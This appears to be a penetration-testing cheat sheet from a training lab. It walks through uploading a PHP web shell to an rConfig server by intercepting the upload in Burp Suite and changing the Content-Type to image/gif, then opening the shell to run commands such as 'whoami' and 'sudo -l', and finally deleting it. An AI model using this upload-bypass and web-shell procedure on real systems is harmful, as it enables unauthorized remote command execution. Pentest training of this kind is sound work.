# PHP Web Shells 

## Simple Placeholder Guide

* `<TARGET_IP>` : Target machine IP address (example: `10.129.201.101`).
* `<SHELL_FILE>` : Name of your PHP web shell file (example: `connect.php`).
* `<UPLOAD_PATH>` : Folder path on the server where the file gets saved (example: `/images/vendor`).
* `<PROXY_IP>` : Your local Burp Suite IP (usually `127.0.0.1`).
* `<PROXY_PORT>` : Burp Suite listening port (usually `8080`).

---

## 1. Save File Hash for Reporting (MD5 / SHA1)
* **Use Case:** Create a unique digital fingerprint (hash) of your PHP web shell before uploading, so you can document it in your pentest report.
* **Command:**
  ```bash
  md5sum <SHELL_FILE>
  sha1sum <SHELL_FILE>
  ```
* **Example:**
  ```bash
  md5sum connect.php
  sha1sum connect.php
  ```

---

## 2. Set Browser Proxy for Burp Suite
* **Use Case:** Send your browser upload traffic through Burp Suite so you can catch and edit the file upload request.
* **Settings:**
  ```text
  HTTP Proxy : <PROXY_IP>
  Port       : <PROXY_PORT>
  ```
* **Example:**
  ```text
  HTTP Proxy : 127.0.0.1
  Port       : 8080
  ```

---

## 3. Bypass Upload Filter in Burp Suite
* **Use Case:** Trick the website into accepting a `.php` file as an image file (like `.gif`).
* **Header Change (inside POST request):**
  ```http
  # Change from:
  Content-Type: application/x-php

  # Change to:
  Content-Type: image/gif
  ```
* **Example:**
  ```text
  1. Turn Intercept ON in Burp Suite.
  2. Upload connect.php on rConfig (Devices > Vendors > Add Vendor).
  3. Find the POST request in Burp Suite.
  4. Replace "application/x-php" with "image/gif".
  5. Click Forward twice, then turn Intercept OFF.
  ```

---

## 4. Open the Uploaded PHP Web Shell
* **Use Case:** Open your uploaded PHP shell in the browser to run OS commands on the target server.
* **URL Format:**
  ```text
  http://<TARGET_IP><UPLOAD_PATH>/<SHELL_FILE>
  ```
* **Example:**
  ```text
  [http://10.129.201.101/images/vendor/connect.php](http://10.129.201.101/images/vendor/connect.php)
  # Inside the web shell box, try: whoami or sudo -l
  ```

---

## 5. Delete the Web Shell (Cleanup After Reverse Shell)
* **Use Case:** Remove the uploaded `.php` file once you have a stable reverse shell, so you do not leave a backdoor or proof behind.
* **Command:**
  ```bash
  rm <UPLOAD_PATH>/<SHELL_FILE>
  ```
* **Example:**
  ```bash
  rm /home/rconfig/www/images/vendor/connect.php
  ```
